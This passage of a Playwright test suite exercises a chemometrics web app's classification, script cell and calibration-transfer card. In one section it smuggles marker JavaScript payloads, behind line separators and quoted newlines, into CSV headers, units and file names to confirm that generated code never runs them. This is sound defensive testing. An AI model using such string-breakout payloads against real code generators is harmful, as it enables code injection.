  await cd.waitForFunction(() => globalThis.patworksPage.state().from === 1100 && !document.body.dataset.busy && document.getElementById("tile-rmsecv").textContent !== "–", null, { timeout: 60000 });
  await settled();
  await cd.selectOption("#class-source", "cut");
  await settled();
  v = await view();
  check("classes instrument: thresholds on the moisture of JCAMP-DX files; Run it here runs the code shown and agrees", [v?.definition?.startsWith("cut:"), /^Same results: /.test(await runHere())], [true, true]);
  await cd.locator("#script-insert").tap();
  const shownScript = await cd.inputValue("#script");
  await cd.fill("#script", `${shownScript}\nprint(JSON.stringify({ best: cv.bestComponents, test: evaluation.rows.map((row) => row.predicted) }));`);
  await cd.locator("#script-run").tap();
  await cd.waitForFunction(() => /^(Done|Stopped|Failed|Error)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
  const scriptOut = await cd.locator("#script-output pre").allTextContents();
  let scriptResult = null;
  try {
    scriptResult = JSON.parse(scriptOut[scriptOut.length - 1]);
  } catch {
    scriptResult = { status: await cd.textContent("#script-status"), output: scriptOut.slice(-2) };
  }
  check("classes instrument: the code shown (const spectra, then unlabelled) runs in the script cell and gives the page's LV and test classes", [/^Done/.test(await cd.textContent("#script-status")), scriptResult], [true, { best: v.best, test: v.test }]);

  // 5. Instrument files with a reference table of classes.
  const refsText = fixtures.jcamp.find((f) => f.name === "refs.csv").buffer.toString("utf8");
  const refRows = refsText.trim().split("\n").slice(1).map((line) => line.split(","));
  const median = refRows.map((r) => Number(r[2])).sort((a, b) => a - b)[6];
  const classTable = ["Sample,Role,Category", ...refRows.map((r) => [r[0], r[1], Number(r[2]) < median ? "dry" : "wet"].join(","))].join("\n") + "\n";
  await cd.setInputFiles("#spectra-open", [...jcampOnly, { name: "classes.csv", buffer: Buffer.from(classTable) }]);
  await cd.waitForFunction(() => globalThis.patworksPage.classes()?.order[0] === "dry", null, { timeout: 60000 });
  await settled();
  v = await view();
  check("classes instrument: JCAMP-DX files with a table of classes (Category) open as PLS-DA from that column", [v?.definition, v?.order, await cd.evaluate(() => globalThis.patworksPage.state().model)], ["column", ["dry", "wet"], "plsda"]);
  check("classes instrument: Run it here agrees (withReferences reads the class column)", /^Same results: /.test(await runHere()), true);

  // 5b. Text from files never runs: line breaks (U+2028, a quoted newline) in names, headers and units, in
  // each place generated code mentions them. Run it here runs the code shown in a worker; so does the
  // script cell. Nothing injected may run anywhere (no global set on the page, no INJECTED output).
  {
    const { jcampFile: jcampText, synthetic: makeSpectra } = await import(join(root, "tools/page_fixtures.mjs"));
    const LS = "\u2028";
    const payload = (tag) => `globalThis.__pwned${tag}=(localStorage.length+1);console.log("INJECTED ${tag}");//`;
    const styleOf = (y) => (y < 10.6 ? "lager" : y < 11.5 ? "pilsner" : "strong");
    const quote = (text) => `"${text.replace(/"/g, '""')}"`;
    const beerCsv = ({ classHeader = null, responseHeader = null }) =>
      [
        ["id", "role", ...(classHeader !== null ? [quote(classHeader)] : []), ...(responseHeader !== null ? [quote(responseHeader)] : []), ...beerJson.axis].join(","),
        ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", ...(classHeader !== null ? [styleOf(beerJson.calibration.y[i])] : []), ...(responseHeader !== null ? [beerJson.calibration.y[i]] : []), ...row].join(",")),
        ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", ...(classHeader !== null ? [styleOf(beerJson.test.y[i])] : []), ...(responseHeader !== null ? [beerJson.test.y[i]] : []), ...row].join(",")),
      ].join("\n") + "\n";
    const jdx = fixtures.jcamp.filter((f) => f.name.endsWith(".jdx"));
    const refs = fixtures.jcamp.find((f) => f.name === "refs.csv").buffer.toString("utf8");
    const refRows = refs.trim().split("\n").slice(1).map((line) => line.split(","));
    const unitSpectra = makeSpectra({ count: 12, axis: Array.from({ length: 101 }, (_, k) => 1100 + 2 * k), seed: 11 }).rows.map((values, i) => ({
      name: `s${String(i + 1).padStart(2, "0")}.jdx`,
      buffer: Buffer.from(jcampText({ title: `Sample ${String(i + 1).padStart(2, "0")}`, first: 1100, last: 1300, values, units: `nm${LS}${payload("U")}` })),
    }));
    const sources = [
      ["a CSV class header with U+2028", [{ name: "a.csv", buffer: Buffer.from(beerCsv({ classHeader: `style${LS}${payload("A")}` })) }]],
      ["a CSV class header with a quoted newline", [{ name: "b.csv", buffer: Buffer.from(beerCsv({ classHeader: `style\n${payload("B")}` })) }]],
      ["a CSV file name with U+2028", [{ name: `beer${LS}${payload("C")}.csv`, buffer: Buffer.from(beerCsv({ classHeader: "class" })) }]],
      ["a CSV response header with U+2028 (thresholds)", [{ name: "d.csv", buffer: Buffer.from(beerCsv({ responseHeader: `extract${LS}${payload("D")} (%)` })) }]],
      ["a CSV response unit with a quoted newline (thresholds)", [{ name: "e.csv", buffer: Buffer.from(beerCsv({ responseHeader: `extract (%\n${payload("E")})` })) }]],
      ["a reference table's class header with U+2028", [...jdx, { name: "classes.csv", buffer: Buffer.from([`Sample,Role,${quote(`style${LS}${payload("T")}`)}`, ...refRows.map((r, i) => [r[0], r[1], i % 2 ? "dry" : "wet"].join(","))].join("\n") + "\n") }]],
      ["a reference table's response header with U+2028 (thresholds)", [...jdx, { name: "refs.csv", buffer: Buffer.from(refs.replace("Moisture (%)", quote(`Moisture${LS}${payload("R")} (%)`))) }]],
      ["a JCAMP-DX axis unit (##XUNITS) with U+2028 (thresholds)", [...unitSpectra, { name: "refs.csv", buffer: Buffer.from(refs) }]],
      ["a JCAMP-DX file name with U+2028 (thresholds)", [...jdx.map((f, i) => (i ? f : { name: `s01${LS}${payload("N")}.jdx`, buffer: f.buffer })), { name: "refs.csv", buffer: Buffer.from(refs) }]],
    ];
    const outcomes = [];
    for (const [label, files] of sources) {
      await open(`${origin}/?lv=4`);
      await cd.evaluate(() => (document.getElementById("file-status").textContent = ""));
      await cd.setInputFiles("#spectra-open", files);
      await cd.waitForFunction(() => /Opened|not opened|were not opened/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
      await settled();
      const opened = /^Opened/.test(await cd.textContent("#file-status"));
      let ran = "not opened";
      let script = "";
      if (opened) {
        if ((await cd.evaluate(() => globalThis.patworksPage.state().model)) !== "plsda") {
          await cd.selectOption("#class-source", "cut");
          await settled();
        }
        ran = /^Same results: /.test(await runHere()) ? "same" : await cd.textContent("#code-status");
        await cd.locator("#script-insert").tap();
        await cd.locator("#script-run").tap();
        await cd.waitForFunction(() => /^(Done|Stopped|Failed|Error)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
        script = `${await cd.textContent("#script-status")} ${await cd.textContent("#script-output")}`;
      }
      const injected = await cd.evaluate(() => Object.keys(globalThis).filter((key) => key.startsWith("__pwned")));
      outcomes.push([label, opened ? ran : "not opened", /INJECTED/.test(script), injected, opened ? /^Done/.test(script) : true]);
    }
    check(
      "classes: text from files with line breaks never runs: in 9 places, Run it here (in a worker) and the script cell run only the code shown",
      outcomes.filter(([, ran, printed, injected, done]) => !(ran === "same" || ran === "not opened") || printed || injected.length || !done),
      [],
    );
    check("classes: the class headers with line breaks are not class columns (a text column under another header is refused)", outcomes.filter(([label]) => /class header/.test(label)).map(([, ran]) => ran), ["not opened", "not opened", "not opened"]);
  }

  // 6. iPad: 44 px controls with labels, no sideways scrolling, in landscape and portrait.
  await open(`${origin}/?model=plsda&classes=${encodeURIComponent("cut:10.6,11.5")}`);
  for (const [label, size] of [["landscape", { width: 1080, height: 810 }], ["portrait", { width: 810, height: 1080 }]]) {
    await cd.setViewportSize(size);
    await cd.waitForTimeout(200);
    check(
      `classes iPad ${label}: the Classes and Model controls are 44 px tall and labelled; the page does not scroll sideways`,
      await cd.evaluate(() => [
        [...document.querySelectorAll("#class-controls select, #class-controls input, #model, #lv")]
          .filter((control) => control.offsetParent !== null)
          .filter((control) => control.getBoundingClientRect().height < 44 || !(control.labels?.length || control.getAttribute("aria-label")))
          .map((control) => control.id),
        document.documentElement.scrollWidth <= window.innerWidth,
      ]),
      [[], true],
    );
  }
  await cdContext.close();
}

// ------------------------------------------------------------------
// Calibration transfer card (web/transfer-card.js, transfer-worker.js): the
// model on screen applied to a secondary instrument through DS, PDS and SST,
// against the same patworks.js calls made here; the README's table for
// beer's simulated second instrument; a secondary CSV file generated here
// on another axis (interpolation, refusals); blind mode; staleness; the code;
// the exports; the iPad layout. (Each of these failed before the card existed.)
{
  const transferDone = (target) => target.waitForFunction(() => !document.body.dataset.transfer && !globalThis.patworksTransfer.running(), null, { timeout: 120000 });
  const runTransfer = async (target) => {
    await target.locator("#transfer-run").tap();
    await transferDone(target);
    await target.evaluate(() => globalThis.patworksTransfer.scored());
    await target.waitForTimeout(50);
    await target.evaluate(() => globalThis.patworksTransfer.scored());
  };
  const tr = (target) => target.evaluate(() => globalThis.patworksTransfer.result());
  const openCard = async (target) => {
    await target.locator("#transfer-panel > summary").tap();
    await target.waitForFunction(() => globalThis.patworksTransfer);
  };
  const example = async (target) => {
    await target.locator("#transfer-example").tap();
    await transferDone(target);
    await target.waitForFunction(() => globalThis.patworksTransfer.secondary());
  };
  const setMethod = async (target, method, fields = {}) => {
    await target.selectOption("#transfer-method", method);
    for (const [id, value] of Object.entries(fields)) {
      if (typeof value === "boolean") await target.setChecked(id, value);
      else await target.fill(id, String(value));
    }
  };
  // The README's computation in the page's own patworks.js: SNV + 4-LV PLS on C1-C40, the simulated second
  // instrument (docs/SCRIPT_RECIPES.md), standards C1, C5, ..., C37; `body` gets pw, cal, test, second (on the axis), ids.
  const SIM = `
    const ax = Array.from(beer.axis), p = ax.length;
    const kern = Array.from({ length: 13 }, (_, k) => Math.exp(-((k - 6) ** 2) / (2 * 1.2 ** 2)));
    const ksum = kern.reduce((a, b) => a + b);
    const s = pw.interpolateAxis({ X: beer.X, rows: beer.rows, cols: p, axis: ax }, { commonXAxis: ax.map((a) => a - 1.5), method: "linear", left: null, right: null });
    const blur = Array.from({ length: beer.rows }, (_, i) => ax.map((_, j) => kern.reduce((v, w, k) => v + (w / ksum) * s.X[i * p + Math.min(p - 1, Math.max(0, j + k - 6))], 0)));
    const gain = ax.map((a) => 0.97 + (0.06 * (a - ax[0])) / (ax[p - 1] - ax[0]));
    const delta = blur.map((r, i) => r.map((v, j) => v - beer.X[i * p + j]));
    const second = pw.addOffset(pw.scaleByFactor(pw.addOffset(beer, delta), gain), 0.02);`;
  const api = (target, body, arg) =>
    target.evaluate(
      async ([code, a]) => {
        const pw = await import(new URL("patworks.js", location.href).href);
        await pw.load();
        const beer = await pw.datasets.load("beer");
        return new Function("pw", "beer", "arg", `return (async () => { ${code} })();`)(pw, beer, a);
      },
      [SIM + body, arg],
    );
  const close = (a, b, tol = 1e-12) => Math.abs(a - b) <= tol * Math.max(1, Math.abs(b));
  const AsyncRun = (target, code, files = {}) =>
    target.evaluate(
      async ([text, f]) => {
        const AsyncFunction = (async () => {}).constructor;
        const out = await new AsyncFunction("files", text.replace(/\n\(\{ rmsep, transfer: transfer\.describe\(\) \}\);$/, "\nreturn { rmsep, transfer: transfer.describe() };"))(f);
        return { rmsep: out.rmsep, standards: out.transfer.standards.primary.ids };
      },
      [code, files],
    );

  // The card's code run in the page's script cell, with the files attached there: its RMSEPs.
  const runInCell = async (target, code) => {
    await target.fill("#script", code.replace(/\n\(\{ rmsep, transfer: transfer\.describe\(\) \}\);$/, "\nprint(JSON.stringify(rmsep));"));
    await target.locator("#script-run").tap();
    await target.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
    const error = await target.locator("#script-output pre.error").count();
    return error ? { error: await target.locator("#script-output pre.error").first().textContent() } : JSON.parse(await target.locator("#script-output pre").last().textContent());
  };
  // A JCAMP-DX file of one spectrum, (X++(Y..Y)) with one value per line.
  const jcamp = (title, axis, y, xunits) =>
    [`##TITLE=${title}`, "##JCAMP-DX=4.24", "##DATA TYPE=NEAR INFRARED SPECTRUM", `##XUNITS=${xunits}`, "##YUNITS=ABSORBANCE", "##XFACTOR=1", "##YFACTOR=1", `##FIRSTX=${axis[0]}`, `##LASTX=${axis[axis.length - 1]}`, `##NPOINTS=${axis.length}`, `##FIRSTY=${y[0]}`, "##XYDATA=(X++(Y..Y))", ...axis.map((x, j) => `${x} ${y[j]}`), "##END="].join("\n");
  const tc = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const tp = await tc.newPage();
  tp.on("console", (message) => message.type() === "error" && errors.push(`transfer: ${message.text()}`));
  tp.on("pageerror", (error) => errors.push(`transfer: ${error.message}`));
  tp.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  await ready(tp, `${origin}/?lv=4`);
  check("transfer: the card's module loads only when the card is first opened", await tp.evaluate(() => Boolean(globalThis.patworksTransfer)), false);
  await openCard(tp);
  check("transfer: the card names the model it transfers", await tp.textContent("#transfer-model"), "Transfers the model on screen: SNV, 400–2250 nm, 4 LV, venetian blinds (5 folds); fitted on 40 calibration beers of the primary instrument.");
  check("transfer: nothing to run before secondary spectra are open; beer offers the example", [await tp.isEnabled("#transfer-run"), await tp.isVisible("#transfer-example")], [false, true]);
  await example(tp);
  check(
    "transfer: the example is beer's 60 spectra on the simulated second instrument, with the README's standards",
    [(await tp.evaluate(() => globalThis.patworksTransfer.secondary())).ids.length, await tp.inputValue("#transfer-std-mode"), await tp.inputValue("#transfer-std-ids"), await tp.textContent("#transfer-std-note")],
    [60, "list", "C1, C5, C9, C13, C17, C21, C25, C29, C33, C37", "10 standards: C1, C5, C9, C13, C17, …, C37 (of 40 common ids)."],
  );
  const smallControls = (target) =>
    target.evaluate(() =>
      [...document.querySelectorAll("#transfer-card button, #transfer-card select, #transfer-card textarea, #transfer-card input:not([type=file]):not([type=checkbox]), #transfer-card label.button, #transfer-card summary, #transfer-card .check-option")]
        .filter((e) => e.offsetParent)
        .map((e) => [e.id || e.textContent.trim().slice(0, 20), Math.round(e.getBoundingClientRect().height)])
        .filter(([, h]) => h < 44),
    );
  check("transfer: every control of the card is at least 44 px tall on an iPad", await smallControls(tp), []);

  // 1. The README's table, live: DS with background correction, PDS W = 7 with 2 LV, SST with 4 components.
  const readme = {};
  for (const [name, method, fields] of [
    ["DS", "DirectStandardization", { "#transfer-ds-bg": true }],
    ["PDS", "PiecewiseDirectStandardization", { "#transfer-pds-window": 7, "#transfer-pds-components": 2 }],
    ["SST", "SpectralSpaceTransform", { "#transfer-sst-components": 4 }],
  ]) {
    await setMethod(tp, method, fields);
    await runTransfer(tp);
    readme[name] = await tr(tp);
  }
  const fmt = (r) => [r.rmsep.primary.rmse.toFixed(4), r.rmsep.untransferred.rmse.toFixed(4), r.rmsep.transferred.rmse.toFixed(4)];
  check(
    "transfer: beer reproduces the README (primary 0.7922; secondary 4.7086; DS 0.7474, PDS 0.7485, SST 0.3964) on 20 secondary test beers",
    [fmt(readme.DS), fmt(readme.PDS)[2], fmt(readme.SST)[2], readme.SST.scored.length, readme.SST.scored[0], readme.SST.standards],
    [["0.7922", "4.7086", "0.7474"], "0.7485", "0.3964", 20, "T1", ["C1", "C5", "C9", "C13", "C17", "C21", "C25", "C29", "C33", "C37"]],
  );
  const readmeApi = await api(
    tp,
    `const cal = beer.role("calibration"), test = beer.role("test");
     const cal2 = second.role("calibration"), test2 = second.role("test");
     const model = await pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })).fit(cal);
     const ids = Array.from({ length: 10 }, (_, k) => "C" + (4 * k + 1));
     const std = { primary: cal.select(ids), secondary: cal2.select(ids) };
     const rmse = async (d) => (await pw.evaluate(test, await model.predict(d))).rmse;
     const out = { primary: await rmse(test), untransferred: await rmse(test2) };
     for (const [name, m] of [["DS", pw.directStandardization({ backgroundCorrection: true })], ["PDS", pw.piecewiseDirectStandardization({ windowLength: 7, numComponents: 2 })], ["SST", pw.spectralSpaceTransform({ numComponents: 4 })]]) {
       const t = await m.fit(std);
       out[name] = await rmse(await t.transform(test2));
       if (name === "SST") out.transformed = Array.from((await t.transform(second)).X);
     }
     return out;`,
  );
  check(
    "transfer: the card's numbers equal the README's computation through patworks.js (RMSEP to 1e-12, every transferred value)",
    [
      close(readme.SST.rmsep.primary.rmse, readmeApi.primary),
      close(readme.SST.rmsep.untransferred.rmse, readmeApi.untransferred),
      close(readme.DS.rmsep.transferred.rmse, readmeApi.DS),
      close(readme.PDS.rmsep.transferred.rmse, readmeApi.PDS),
      close(readme.SST.rmsep.transferred.rmse, readmeApi.SST),
      readme.SST.transformedX.length === readmeApi.transformed.length && readme.SST.transformedX.every((v, k) => close(v, readmeApi.transformed[k], 1e-11)),
      close(readme.SST.rmsep.primary.rmse, (await tp.evaluate(() => globalThis.patworksPage.numbers())).rmsep, 1e-9),
    ],
    [true, true, true, true, true, true, true],
  );
  const table = await tp.textContent("#transfer-table");
  check(
    "transfer: the table and text say transfer on standards, and the README caveat",
    [
      /the secondary after SST \(4 components\)20 secondary test beers0\.3964/.test(table),
      /^Transfer on standards: the map was learnt from 10 transfer standards/.test(await tp.textContent("#transfer-text")),
      /is chance, not a better model/.test(await tp.textContent("#transfer-caveat")),
    ],
    [true, true, true],
  );
  // The code the card shows runs and gives the same numbers.
  const ran = await AsyncRun(tp, readme.SST.code);
  check(
    "transfer: the card's code runs (pw.spectralSpaceTransform … withModel) and gives its numbers",
    [close(ran.rmsep.primaryTest, readme.SST.rmsep.primary.rmse), close(ran.rmsep.secondaryAsMeasured, readme.SST.rmsep.untransferred.rmse), close(ran.rmsep.secondaryTransferred, readme.SST.rmsep.transferred.rmse), ran.standards.length],
    [true, true, true, 10],
  );
  // The plot: one standard on the three instruments' terms.
  check("transfer: the plot offers the 10 standards", await tp.locator("#transfer-standard option").count(), 10);
  await tp.selectOption("#transfer-standard", "C9");
  check("transfer: the plot names the standard shown", /^Transfer standard C9 on the model's axis/.test(await tp.getAttribute("#chart-transfer", "aria-label")), true);

  // 2. Exports: the transferred spectra in the layout fromCSV reads; the predictions.
  const csvBack = await tp.evaluate(async () => {
    const pw = await import(new URL("patworks.js", location.href).href);
    const r = globalThis.patworksTransfer.result();
    const back = pw.datasets.fromCSV(r.spectraCsv);
    return { ids: back.ids, rows: back.rows, cols: back.cols, same: Array.from(back.X).every((v, k) => v === r.transformedX[k]), y: back.y[0], predictionsHead: r.predictionsCsv.split("\n")[0], predictionsT1: r.predictionsCsv.split("\n").find((line) => line.startsWith("T1,")) };
  });
  check(
    "transfer: the transferred spectra CSV reads back with fromCSV (60 rows, 926 values, every value the same); the predictions CSV has its columns",
    [csvBack.rows, csvBack.cols, csvBack.same, Number.isFinite(csvBack.y), csvBack.predictionsHead, csvBack.predictionsT1.split(",").length, csvBack.predictionsT1.split(",")[2]],
    [60, 926, true, true, "id,role,standard,scored,measured_pct_plato,predicted_untransferred_pct_plato,predicted_transferred_pct_plato,residual_untransferred_pct_plato,residual_transferred_pct_plato,reference_note", 10, "0"],
  );
  const [download] = await Promise.all([tp.waitForEvent("download"), tp.locator("#transfer-download-predictions").tap()]);
  check("transfer: the predictions download is named for the model and the transfer", /^patworks-beer-snv-4lv-400-2250nm-venetian5-.*transfer-sst-10std-predictions\.csv$/.test(download.suggestedFilename()), true);

  // 3. Stale: a change of the model or of a setting marks the result stale and blocks the exports; back again, current.
  await tp.selectOption("#lv", "5");
  check("transfer: a new model marks the result stale; exports disabled", [(await tr(tp)).stale, await tp.isVisible("#transfer-stale"), await tp.isEnabled("#transfer-download-spectra")], [true, true, false]);
  await tp.selectOption("#lv", "4");
  check("transfer: back to the model it was run with, current again", (await tr(tp)).stale, false);
  await tp.fill("#transfer-sst-components", "3");
  check("transfer: a changed transfer setting marks it stale", [(await tr(tp)).stale, /^Stale: computed for SNV, 400–2250 nm, 4 LV/.test(await tp.textContent("#transfer-stale"))], [true, true]);
  await tp.fill("#transfer-sst-components", "4");

  // Stop: a run ends at once, the page stays usable, the earlier result is kept, and the next run works.
  await tp.evaluate(() => globalThis.patworksTransfer.slowWorker(60000));
  await tp.locator("#transfer-run").tap();
  await tp.waitForFunction(() => globalThis.patworksTransfer.running() === "transfer");
  await tp.selectOption("#lv", "5"); // the page keeps fitting while the transfer runs
  const lvWhileRunning = await tp.textContent("#tile-lv");
  await tp.locator("#transfer-stop").tap();
  await transferDone(tp);
  check(
    "transfer: Stop ends a run at once; the page refits meanwhile; the earlier result is kept (now stale)",
    [lvWhileRunning, /^Stopped after .*; the result below is from an earlier run\.$/.test(await tp.textContent("#transfer-status")), (await tr(tp)).label, (await tr(tp)).stale],
    ["5", true, "SST (4 components)", true],
  );
  await tp.evaluate(() => globalThis.patworksTransfer.slowWorker(0));
  await tp.selectOption("#lv", "4");
  await runTransfer(tp);
  check("transfer: after Stop, a new run works", [(await tr(tp)).stale, (await tr(tp)).rmsep.transferred.rmse.toFixed(4)], [false, "0.3964"]);

  // 4. Standards by Kennard-Stone (pw.selectSamples on the primary spectra), and the library's refusals.
  await tp.selectOption("#transfer-std-mode", "ks");
  await tp.fill("#transfer-std-count", "8");
  await runTransfer(tp);
  const ks = await tr(tp);
  const ksApi = await api(tp, `const cal = beer.role("calibration"); return (await pw.selectSamples(cal, { count: 8, method: "kennard-stone", included: cal.ids })).ids;`);
  check("transfer: Kennard-Stone standards = pw.selectSamples(cal, { count: 8, method: \"kennard-stone\" })", [ks.standards, /pw\.selectSamples\(cal, \{ count: 8, method: "kennard-stone", included: \[/.test(ks.code)], [ksApi, true]);
  await tp.fill("#transfer-std-count", "3");
  await tp.locator("#transfer-run").tap();
  await transferDone(tp);
  check(
    "transfer: too few standards for SST with 4 components is refused with the library's error",
    await tp.textContent("#transfer-status"),
    "The transfer could not be run: COMPONENTS_UNAVAILABLE: NumComponents cannot exceed min(samples, twice spectral width) = 3. (patworks:adaptation:TooManyComponents)",
  );
  await setMethod(tp, "PiecewiseDirectStandardization", { "#transfer-pds-pooling": 2 });
  await tp.locator("#transfer-run").tap();
  check("transfer: an even pooling window is refused with the library's error", /^INVALID_OPTION: poolingWindow must be an odd full window width/.test(await tp.textContent("#transfer-status")), true);
  await tp.fill("#transfer-pds-pooling", "1");
  await tp.selectOption("#transfer-std-mode", "list");
  await tp.fill("#transfer-std-ids", "C1, C99, T3");
  check(
    "transfer: listed ids that are not calibration samples in both are refused before running, the ids read listed",
    [await tp.isEnabled("#transfer-run"), await tp.textContent("#transfer-std-note")],
    [false, 'Read 3 ids: "C1", "C99", "T3". "C99", "T3" are not calibration samples of the model in the secondary file (outside its test rows); standards must be both.'],
  );
  // Ids typed in other ways: a comma list wrapped over lines, a tab-separated row (pasted from a spreadsheet), a quoted id with a comma.
  await tp.fill("#transfer-std-ids", "C1, C5, C9,\nC13, C17");
  const wrapped = await tp.textContent("#transfer-std-note");
  await tp.fill("#transfer-std-ids", "C1\tC5\tC9");
  const tabbed = await tp.textContent("#transfer-std-note");
  await tp.fill("#transfer-std-ids", '"C1, rerun", C5');
  const quotedNote = await tp.textContent("#transfer-std-note");
  check(
    "transfer: ids as a wrapped comma list, a tab-separated row, one per line (with spaces) and a quoted id with a comma",
    [
      wrapped,
      tabbed,
      quotedNote,
      await tp.evaluate(() => [globalThis.patworksTransfer.parseIds("C1 a\nC5 b"), globalThis.patworksTransfer.parseIds('"C1, rerun"\tC5;C9'), globalThis.patworksTransfer.parseIds("C1\nC5,C9")]),
    ],
    [
      "5 standards: C1, C5, C9, C13, C17 (of 40 common ids).",
      "3 standards: C1, C5, C9 (of 40 common ids).",
      'Read 2 ids: "C1, rerun", "C5". "C1, rerun" is not a calibration sample of the model in the secondary file (outside its test rows); standards must be both.',
      [["C1 a", "C5 b"], ["C1, rerun", "C5", "C9"], ["C1", "C5", "C9"]],
    ],
  );
  await tp.selectOption("#transfer-std-mode", "all");
  check("transfer: every common id: 40 standards", await tp.textContent("#transfer-std-note"), "40 standards: C1, C2, C3, C4, C5, …, C40, every calibration sample of the model in both files.");

  // 5. A secondary CSV file generated here: the simulated instrument resampled onto 401, 405, …, 2249 nm.
  const fixture = await api(
    tp,
    `const grid = Array.from({ length: 463 }, (_, k) => 401 + 4 * k);
     const resampled = pw.interpolateAxis(second, { commonXAxis: grid, method: "linear" });
     const far = pw.interpolateAxis(second, { commonXAxis: grid, method: "linear" });
     const shifted = new pw.Dataset({ ...far, axis: Float64Array.from(grid, (v) => v + 3000) });
     const strangers = new pw.Dataset({ ...resampled, ids: resampled.ids.map((id) => "X" + id) });
     return { csv: pw.datasets.toCSV(resampled), far: pw.datasets.toCSV(shifted), strangers: pw.datasets.toCSV(strangers) };`,
  );
  const openSecondary = async (name, text) => {
    await tp.locator("#transfer-open").setInputFiles({ name, mimeType: "text/csv", buffer: Buffer.from(text) });
    await tp.waitForFunction((n) => document.getElementById("transfer-file-status").textContent.includes(n), name);
  };
  await openSecondary("strangers.csv", fixture.strangers);
  check("transfer: a file without one of the model's ids is refused", /^strangers\.csv was not opened: none of its ids \(XC1, XC2, XC3, …, XT20\) is a calibration beer of the model/.test(await tp.textContent("#transfer-file-status")), true);
  await openSecondary("far.csv", fixture.far);
  check("transfer: spectra whose axis does not overlap the model's are refused", [await tp.isEnabled("#transfer-run"), /their ranges do not overlap: there is nothing to transfer/.test(await tp.textContent("#transfer-axis-note"))], [false, true]);
  await openSecondary("second-instrument.csv", fixture.csv);
  check(
    "transfer: a secondary CSV on another axis: opened through the page's reader, attached to the script cell; interpolation offered, not done unasked",
    [(await tp.evaluate(() => globalThis.patworksTransfer.secondary())).axis.length, /second-instrument\.csv/.test(await tp.textContent("#script-files")), await tp.isVisible("#transfer-axis"), await tp.isChecked("#transfer-interpolate"), await tp.isEnabled("#transfer-run")],
    [463, true, true, false, false],
  );
  await tp.setChecked("#transfer-interpolate", true);
  check("transfer: the window 400–2250 nm reaches beyond 401–2249 nm: refused (nothing is extrapolated)", [await tp.isEnabled("#transfer-run"), /the window reaches beyond them \(401–2249\): nothing is extrapolated/.test(await tp.textContent("#transfer-axis-note"))], [false, true]);
  await tp.fill("#window-from", "410");
  await tp.locator("#window-from").press("Tab");
  await tp.fill("#window-to", "2240");
  await tp.locator("#window-to").press("Tab");
  await setMethod(tp, "PiecewiseDirectStandardization", { "#transfer-pds-window": 7, "#transfer-pds-components": 2, "#transfer-pds-pooling": 3 });
  await runTransfer(tp);
  const fileResult = await tr(tp);
  const fileApi = await tp.evaluate(async (text) => {
    const pw = await import(new URL("patworks.js", location.href).href);
    const s = globalThis.patworksPage.state();
    const data = (await pw.datasets.load("beer")).window(s.from, s.to);
    const cal = data.role("calibration");
    const secondary = pw.interpolateAxis(pw.datasets.fromCSV(text), { commonXAxis: Array.from(cal.axis), method: "cubic" });
    const t = await pw.piecewiseDirectStandardization({ windowLength: 7, numComponents: 2, poolingWindow: 3 }).fit({ primary: cal, secondary: secondary.select(cal.ids) });
    const model = await pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })).fit(cal);
    const test = secondary.role("test");
    return { window: [s.from, s.to], transferred: (await pw.evaluate(test, await t.withModel(model).predict(test))).rmse, untransferred: (await pw.evaluate(test, await model.predict(test))).rmse };
  }, fixture.csv);
  check(
    "transfer: the CSV, cubic-interpolated onto 410–2240 nm, double-window PDS on all 40 standards = the same patworks.js calls",
    [fileApi.window, fileResult.standards.length, close(fileResult.rmsep.transferred.rmse, fileApi.transferred), close(fileResult.rmsep.untransferred.rmse, fileApi.untransferred), /pw\.interpolateAxis\(secondary, \{ commonXAxis: Array\.from\(cal\.axis\), method: "cubic" \}\)/.test(fileResult.code)],
    [[410, 2240], 40, true, true, true],
  );
  const fileRan = await AsyncRun(tp, fileResult.code, { "secondary/second-instrument.csv": fixture.csv });
  check("transfer: its code (reading files[\"secondary/second-instrument.csv\"]) runs and agrees", close(fileRan.rmsep.secondaryTransferred, fileResult.rmsep.transferred.rmse), true);
  await tp.locator("#transfer-results .check-code > summary").tap();
  check("transfer: with interpolation, the standard, the code and the exports in view, every control is at least 44 px tall", [await tp.isVisible("#transfer-interp-method"), await tp.isVisible("#transfer-standard"), await tp.isVisible("#transfer-copy"), await tp.isVisible("#transfer-download-spectra"), await smallControls(tp)], [true, true, true, true, []]);
  // pchip and linear interpolation: the same calls.
  for (const method of ["pchip", "linear"]) {
    await tp.selectOption("#transfer-interp-method", method);
    check(`transfer: another interpolation (${method}) makes the result stale`, (await tr(tp)).stale, true);
    await runTransfer(tp);
    const mine = await tr(tp);
    const theirs = await tp.evaluate(async ([text, how]) => {
      const pw = await import(new URL("patworks.js", location.href).href);
      const s = globalThis.patworksPage.state();
      const cal = (await pw.datasets.load("beer")).window(s.from, s.to).role("calibration");
      const secondary = pw.interpolateAxis(pw.datasets.fromCSV(text), { commonXAxis: Array.from(cal.axis), method: how });
      const t = await pw.piecewiseDirectStandardization({ windowLength: 7, numComponents: 2, poolingWindow: 3 }).fit({ primary: cal, secondary: secondary.select(cal.ids) });
      const model = await pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })).fit(cal);
      const test = secondary.role("test");
      return (await pw.evaluate(test, await t.withModel(model).predict(test))).rmse;
    }, [fixture.csv, method]);
    check(`transfer: ${method} interpolation = pw.interpolateAxis(…, { method: "${method}" }) and the same transfer`, [close(mine.rmsep.transferred.rmse, theirs), mine.code.includes(`method: "${method}"`)], [true, true]);
  }

  // Another response: not scored, said why; the transfer and the spectra export still work, each labelled as it is.
  const density = await api(tp, `const d = new pw.Dataset({ ...second, responseName: "Density", responseUnit: "g/L", y: second.y.map((v) => v * 10) }); return pw.datasets.toCSV(d);`);
  await openSecondary("density.csv", density);
  check(
    "transfer: a secondary file of another unit says it will not be scored unless confirmed; Score anyway is offered, off, naming both",
    [
      /Nothing will be scored unless you confirm below that they are the same quantity: the secondary file's reference values are Density \(g\/L\), and the model predicts Original extract \(% Plato\)/.test(await tp.textContent("#transfer-file-status")),
      await tp.isVisible("#transfer-same-response"),
